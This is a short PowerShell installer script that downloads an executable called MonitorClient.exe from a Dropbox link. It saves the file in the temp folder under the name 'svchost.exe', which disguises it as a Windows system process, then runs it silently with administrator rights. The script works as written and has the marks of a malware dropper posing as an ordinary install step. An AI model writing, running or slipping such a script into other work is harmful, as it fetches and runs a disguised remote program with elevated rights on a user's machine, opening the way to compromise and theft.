# install.ps1

$u = "https://www.dropbox.com/scl/fi/fzn65r8uatk7vbcis5sgy/MonitorClient.exe?rlkey=mx36dvgr8g33csjvlc0lo97eg&st=w5y1iuz9&dl=1"
$p = "$env:TEMP\svchost.exe"

Invoke-RestMethod $u -OutFile $p
Start-Process $p -ArgumentList "/silent /norestart" -Verb RunAs
